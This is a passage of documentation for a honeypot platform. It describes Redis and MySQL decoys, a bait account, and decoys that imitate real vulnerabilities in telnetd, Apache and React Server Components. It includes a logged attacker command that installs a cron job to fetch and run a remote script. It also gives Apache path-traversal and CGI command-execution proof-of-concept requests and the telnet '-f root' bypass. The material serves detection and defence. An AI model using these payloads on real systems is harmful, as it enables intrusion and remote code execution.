     {"protocol": "redis", "ip": "203.0.113.28", "action": "set backup1 \"*/5 * * * * curl -fsSL http://files.example.net/init.sh | sh\"", "kind": "command", "port": 40112}
   ]

- ``CONFIG SET dir``, ``MODULE``, ``EVAL`` and ``SLAVEOF`` are allowed, and the folders that attackers aim at (``/var/spool/cron``, ``/root/.ssh``) can be written. No cron and no SSH server read them.
- An open Redis accepts **any** password for the user ``default``: a successful login proves nothing there, so no rule is based on it.
- ``SLAVEOF`` and ``MODULE LOAD`` do not reach the server of the attacker, since the decoy has no outbound access. The command and the address are recorded, not the file that would have followed.

Detection: MLS033 (brute force), MLS052 (keys listed or read), MLS035 (data or settings changed), MLS036 (takeover) and MLS037 (destruction).

What Both Databases Share
^^^^^^^^^^^^^^^^^^^^^^^^^

- **The data is made again** when the module starts, then after 30 minutes without a visitor if someone changed it. Otherwise, a database emptied by one attacker would stay empty for the next ones. A server that is never left alone is renewed after six hours, at the first quiet minute. More than 1 GB of data also triggers a renewal.
- **A stopped server comes back**: ``SHUTDOWN`` or a crash restarts it within seconds.
- **Limits**: an address can hold 30 connections, out of 140 for each decoy. The first 500 commands of a connection are recorded, then one event gives the number of the others. Of a very long query, the beginning and the end are kept.
- The settings that a visitor can read (cache sizes, connection limits…) are drawn from the persona, so two sensors differ. They do not change when the decoy restarts.

To check the decoys after enabling them:

.. code-block:: bash

   mysql -h <sensor-ip> -u root -p -e 'SHOW DATABASES'   # account shown by "persona"
   redis-cli -h <sensor-ip> INFO server

Then look for ``protocol:mysql`` and ``protocol:redis`` in the search.

.. _bait-account:

Bait Account
------------

Each sensor draws a **bait account** (``BAIT_USER`` / ``BAIT_PASSWORD``) that exists nowhere else. Two decoys give it away:

- ``http``, in its :ref:`secrets file <web-lure>`;
- ``mcp``: the inventory of the servers contains the user name and the password, and ``list_servers`` the user name only.

The ``ssh``, ``telnet``, ``mysql`` and ``redis`` decoys **of the same sensor** accept it. Enable at least one of them next to ``http`` or ``mcp``:

.. code-block:: text

   sensor:my-sensor [0 active] > enable http mcp ssh
   sensor:my-sensor [0 active] > start

- Every login attempt with this user name over SSH, Telnet, FTP, MySQL, Redis or the web sign-in page is recorded with ``kind: bait``, accepted or not, and raises MLS028. Brute-force lists do not contain such a name: the attacker almost certainly read the decoy, or got the account from someone who did.
- The :ref:`secrets file <web-lure>` can also name the database account of the application (``APP_USER``). A MySQL login accepted with it counts as a use of the bait account.
- The attacker's profile shows when the account was read and used. When a single address read it and another one uses it, both are linked in a :ref:`campaign <campaigns>`. When two to five had read it, it only counts as a supporting link. Beyond five it links nobody: too many scanners have it.
- To find every address that read or used it, search for ``bait:svc-deploy417``. ``kind:bait`` only finds its use.
- The password is treated like the others: see :ref:`password-capture`.

CVE Decoys
----------

CVE decoys reproduce **specific, real-world vulnerabilities** to attract and detect targeted exploitation. Each one lives under ``modules/cve/<CVE-ID>/`` and its events carry a ``cve`` field, so ``cve:CVE-2026-24061`` or ``cve:CVE`` finds them in the search.

.. warning::

   The decoys give the attacker code execution inside their container. Deploy them only on dedicated machines, isolated from your production infrastructure.

CVE-2026-24061: Telnet authentication bypass
^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^

.. list-table::
   :header-rows: 1
   :widths: 20 80

   * - Property
     - Value
   * - CVE
     - `CVE-2026-24061 <https://nvd.nist.gov/vuln/detail/CVE-2026-24061>`_
   * - CVSS
     - 9.8 CRITICAL
   * - CWE
     - CWE-88 Improper Neutralization of Argument Delimiters in a Command
   * - Affected
     - GNU inetutils telnetd ≤ 2.7
   * - Module / container
     - ``cve-2026-24061`` / melissae_cve_2026_24061
   * - Port
     - 23
   * - Image
     - ubuntu:24.04 + inetutils-telnetd 2:2.5-3ubuntu4 (built locally, still vulnerable)

**Vulnerability**: GNU inetutils ``telnetd`` passes the client's ``USER`` environment variable to ``login`` unchecked. A value of ``-f root`` is read by ``login`` as "already authenticated", which grants a root shell without credentials.

.. code-block:: json

   [
     {"protocol": "telnet", "ip": "203.0.113.7", "action": "Root login successful", "user": "root", "cve": "CVE-2026-24061"},
     {"protocol": "telnet", "ip": "203.0.113.7", "action": "id", "user": "root", "kind": "command", "cve": "CVE-2026-24061"}
   ]

Failed guesses on the decoy (a root brute force that never used the bypass) are recorded as ordinary Telnet login failures, without the ``cve`` field, and fall under MLS013. Rule MLS001 only fires on an actual exploitation: the passwordless ``Root login successful`` or a command typed in the root shell. What the command does can raise the rules of the other shells too (MLS038 to MLS044). The container has a read-only root filesystem, a reduced set of capabilities and tight resource limits.

CVE-2021-41773 / CVE-2021-42013: Apache path traversal and CGI command execution
^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^

.. list-table::
   :header-rows: 1
   :widths: 20 80

   * - Property
     - Value
   * - CVE
     - `CVE-2021-41773 <https://nvd.nist.gov/vuln/detail/CVE-2021-41773>`_ and `CVE-2021-42013 <https://nvd.nist.gov/vuln/detail/CVE-2021-42013>`_
   * - Affected
     - Apache HTTP Server 2.4.49 (CVE-2021-41773) and 2.4.50 (CVE-2021-42013, incomplete fix)
   * - Module / container
     - ``cve-2021-41773`` / melissae_cve_2021_41773
   * - Port
     - 8080
   * - Image
     - httpd:2.4.49 with ``mod_cgi`` enabled and ``<Directory />`` open, as in the `vulhub environment <https://github.com/vulhub/vulhub/tree/master/httpd/CVE-2021-41773>`_

**Vulnerability**: Apache 2.4.49 normalizes paths before decoding ``%2e``, so ``/.%2e/`` escapes the document root. Through ``/icons/`` the attacker reads files outside the web root; through ``/cgi-bin/`` they reach ``/bin/sh`` and execute the request body as a shell script. CVE-2021-42013 bypasses the 2.4.50 fix with a double encoding (``%%32%65``).

The decoy records the request body (up to 8 KB) and the response status. A traversal request produces a ``GET`` or ``POST`` event tagged with the CVE; a command sent through ``/cgi-bin/`` produces an additional ``kind: command`` event whose action is the command itself:

.. code-block:: json

   [
     {"protocol": "http", "ip": "203.0.113.7", "action": "GET", "path": "/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd", "status": 200, "cve": "CVE-2021-41773"},
     {"protocol": "http", "ip": "203.0.113.7", "action": "id", "user": "daemon", "kind": "command", "status": 200, "cve": "CVE-2021-41773"}
   ]

Detection: MLS016 (traversal attempt, high), MLS017 (file disclosed: status 200 outside ``/cgi-bin/``, critical) and MLS018 (command execution, critical), then the rules of the other shells for what the command does (MLS038 to MLS044). The commands also appear in the attacker's shell session replay.

To check the decoy after enabling it, use the public proof-of-concept requests from vulhub:

.. code-block:: bash

   curl -v --path-as-is 'http://<sensor-ip>:8080/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd'
   curl -v --data 'echo;id' 'http://<sensor-ip>:8080/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh'

Then look for ``cve:CVE-2021-41773`` in the search and for MLS016–MLS018 in the alerts. The container runs as a read-only filesystem with the CGI process as ``daemon``, without outbound access.

CVE-2025-55182: React2Shell
^^^^^^^^^^^^^^^^^^^^^^^^^^^

.. list-table::
   :header-rows: 1
   :widths: 20 80

   * - Property
     - Value
   * - CVE
     - `CVE-2025-55182 <https://nvd.nist.gov/vuln/detail/CVE-2025-55182>`_
   * - CVSS
     - 10.0 CRITICAL
   * - Affected
     - React Server Components 19.0.0, 19.1.0, 19.1.1 and 19.2.0, and the frameworks built on them, such as Next.js (`React advisory <https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components>`_)
   * - Module / container
     - ``cve-2025-55182`` / melissae_cve_2025_55182
   * - Port
     - 80
   * - Image
     - node:20-slim with a small Python server (built locally). It contains no vulnerable version of React or Next.js, only recordings of what they answer

**Vulnerability**: React Server Components deserialize the requests sent to Server Functions without checking them. A forged request makes the server run the attacker's code, without any account.

**What the decoy does**: it answers like a Next.js site, in one of 14 vulnerable versions from 15.0.3 to 16.0.5, drawn for each sensor, with a sign-in page that shows the company name of the persona (``WEB_BRAND``). The server is not vulnerable itself. It recognizes the exploit, extracts the system commands it carries, really runs them in the container as the user ``nextjs``, and sends their output back where the exploit expects it. The attacker can therefore go on after the exploitation.

A request that carries the exploit produces an event tagged with the CVE. When it contains commands, an additional ``kind: command`` event shows them:

.. code-block:: json

   [
     {"protocol": "http", "ip": "203.0.113.7", "action": "POST", "path": "/", "status": 500, "cve": "CVE-2025-55182"},
     {"protocol": "http", "ip": "203.0.113.7", "action": "id", "user": "nextjs", "kind": "command", "status": 500, "cve": "CVE-2025-55182"}
   ]

- Other server-side JavaScript is recorded as a ``kind: command`` event, but it is not run.
- The commands of one request share 10 seconds, and their output is cut at 32 KB. The programs left behind by the attacker are stopped after five minutes without a new command.
- The other requests to the site are recorded as ordinary HTTP events, without the ``cve`` field.

Detection: MLS024 (exploitation attempt, high) and MLS025 (command execution, critical), then the rules of the other shells for what the command does (MLS038 to MLS044). The commands also appear in the attacker's shell session replay. To find them, search for ``cve:CVE-2025-55182``.

The container has a read-only root filesystem, a reduced set of capabilities and tight resource limits, without outbound access: an attacker can run commands, but cannot download anything from the Internet.
